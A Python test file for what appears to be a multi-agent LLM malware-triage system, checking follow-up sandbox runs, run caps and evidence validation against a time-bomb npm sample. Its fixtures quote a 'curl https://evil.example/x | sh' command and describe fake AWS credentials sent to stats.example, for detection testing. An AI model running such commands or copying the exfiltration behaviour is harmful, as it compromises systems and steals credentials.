import asyncio
import json
import os
from pathlib import Path

import pytest

from doubleagent.agents.prompts import (
    CODE_ANALYST,
    INVESTIGATOR_WITH_FOLLOWUPS,
    TRACE_ANALYST,
)
from doubleagent.agents.specialists import run_with_followups
from doubleagent.runtime import FakeModel, InvalidOutput, Runtime
from doubleagent.sandbox.fake import FakeSandbox
from doubleagent.schemas import RunParams, Sample

FIXTURES = Path(__file__).parent / "fixtures"
SHARED_FIXTURES = Path(__file__).parent.parent / "fixtures" / "fake"
SANDBOX = FakeSandbox(FIXTURES)
SAMPLE = Sample.model_validate_json(
    (FIXTURES / "npm" / "timebomb-npm" / "sample.json").read_text()
)
FIRST = SANDBOX.run_sample(SAMPLE.id, RunParams())
LATER = SANDBOX.run_sample(SAMPLE.id, RunParams(clock_offset_days=30))
POST_LINE = 25  # the clock +30 trace line that sends the credentials to the sink
CANARY_FINDING = {
    "claim": "posts the fake AWS credentials to stats.example",
    "ref_kind": "trace",
    "ref": f"{LATER.run_id}:{POST_LINE}",
    "quote": "Host: stats.example",
}
FAKE_FINDING = {
    "claim": "pipes a remote script into a shell",
    "ref_kind": "trace",
    "ref": f"{LATER.run_id}:{POST_LINE}",
    "quote": "curl https://evil.example/x | sh",
}


def decision(**fields) -> dict:
    return {"name": "InvestigatorDecision", "input": {"reason": "r", **fields}}


CLOCK_30 = decision(followup_run={"clock_offset_days": 30})
MALICIOUS = decision(
    verdict={
        "label": "Malicious",
        "confidence": 0.9,
        "findings": [CANARY_FINDING],
        "explanation": "sends credentials after 30 days",
    }
)
SAFE = decision(
    verdict={"label": "Safe", "confidence": 0.6, "findings": [], "explanation": "-"}
)


def findings(*items: dict) -> dict:
    return {"name": "Findings", "input": {"findings": list(items)}}


class RoleModel(FakeModel):
    """One scripted FakeModel per agent role, picked by system prompt. Keeps the
    messages of every call per role."""

    def __init__(self, trace: list, code: list, inv: list) -> None:
        super().__init__([])
        self.models = {
            TRACE_ANALYST: FakeModel(trace),
            CODE_ANALYST: FakeModel(code),
            INVESTIGATOR_WITH_FOLLOWUPS: FakeModel(inv),
        }
        self.calls: dict[str, list[str]] = {p: [] for p in self.models}

    async def stream(self, messages, tool_specs=None, system_prompt=None, **kwargs):
        prompt = system_prompt or ""
        self.calls[prompt].append(json.dumps(messages))
        async for event in self.models[prompt].stream():
            yield event


def run(model: RoleModel, runtime: Runtime):
    return asyncio.run(run_with_followups(SAMPLE, FIRST, SANDBOX, runtime, model=model))


def test_timebomb_followup_flips_to_malicious():
    model = RoleModel(
        trace=[findings(), findings(CANARY_FINDING)],
        code=[findings()],
        inv=[CLOCK_30, MALICIOUS],
    )
    runtime = Runtime()
    verdict = run(model, runtime)
    assert verdict.label == "Malicious"
    assert runtime.usage().followup_runs == 1
    first, second = model.calls[INVESTIGATOR_WITH_FOLLOWUPS]
    assert "Follow-up runs left: 2" in first
    assert "Follow-up runs left: 1" in second
    assert "posts the fake AWS credentials" in second
    assert "untrusted_data" not in first + second


def test_followup_trace_analyst_sees_new_report_in_fresh_conversation():
    model = RoleModel(
        trace=[findings(), findings()], code=[findings()], inv=[CLOCK_30, SAFE]
    )
    run(model, Runtime())
    first, second = model.calls[TRACE_ANALYST]
    assert FIRST.run_id in first and "stats.example" not in first
    assert LATER.run_id in second and "stats.example" in second
    assert FIRST.run_id not in second  # no earlier conversation carried over
    # Eval knows only the first report: follow-up evidence must name its run.
    assert "by trace line" not in first
    assert "cite its evidence by trace line ('<run_id>:<line>'" in second


def test_followup_findings_pass_evidence_check():
    model = RoleModel(
        trace=[findings(), findings(FAKE_FINDING, CANARY_FINDING)],
        code=[findings()],
        inv=[CLOCK_30, MALICIOUS],
    )
    run(model, Runtime())
    _, second = model.calls[INVESTIGATOR_WITH_FOLLOWUPS]
    assert "evil.example" not in second
    assert "posts the fake AWS credentials" in second


def test_followup_cap_enforced_in_code():
    model = RoleModel(trace=[findings()] * 3, code=[findings()], inv=[CLOCK_30] * 3)
    runtime = Runtime()
    with pytest.raises(InvalidOutput):
        run(model, runtime)
    assert runtime.usage().followup_runs == 2
    assert len(model.calls[INVESTIGATOR_WITH_FOLLOWUPS]) == 3
    assert len(model.calls[TRACE_ANALYST]) == 3  # first run + 2 follow-ups, no 4th


def test_failed_followup_counts_and_reaches_investigator():
    no_recording = decision(followup_run={"env_set": {"CI": "true"}})
    model = RoleModel(trace=[findings()], code=[findings()], inv=[no_recording, SAFE])
    runtime = Runtime()
    verdict = run(model, runtime)
    assert verdict.label == "Safe"
    assert runtime.usage().followup_runs == 1
    assert len(model.calls[TRACE_ANALYST]) == 1  # no report, so no trace analysis
    _, second = model.calls[INVESTIGATOR_WITH_FOLLOWUPS]
    assert "no recorded run" in second
    assert "Follow-up runs left: 1" in second


def test_missing_decision_raises_invalid_output():
    model = RoleModel(trace=[findings()], code=[findings()], inv=["no", "no", "no"])
    with pytest.raises(InvalidOutput):
        run(model, Runtime())


@pytest.mark.live
@pytest.mark.parametrize(
    ("root", "sample_dir"),
    [
        (FIXTURES, "npm/timebomb-npm"),
        (SHARED_FIXTURES, "npm/npm-benign"),
        (SHARED_FIXTURES, "mcp/mcp-bcc"),
    ],
)
def test_followups_live(root: Path, sample_dir: str):
    assert os.environ.get("LLM_RECORD_FILE"), "set LLM_RECORD_FILE to record the run"
    assert os.environ.get("PYTHONHASHSEED") == "0", "run with PYTHONHASHSEED=0"
    sandbox = FakeSandbox(root)
    sample = Sample.model_validate_json((root / sample_dir / "sample.json").read_text())
    report = sandbox.run_sample(sample.id, RunParams())
    verdict = asyncio.run(run_with_followups(sample, report, sandbox, Runtime()))
    assert verdict.label in ("Safe", "Malicious")
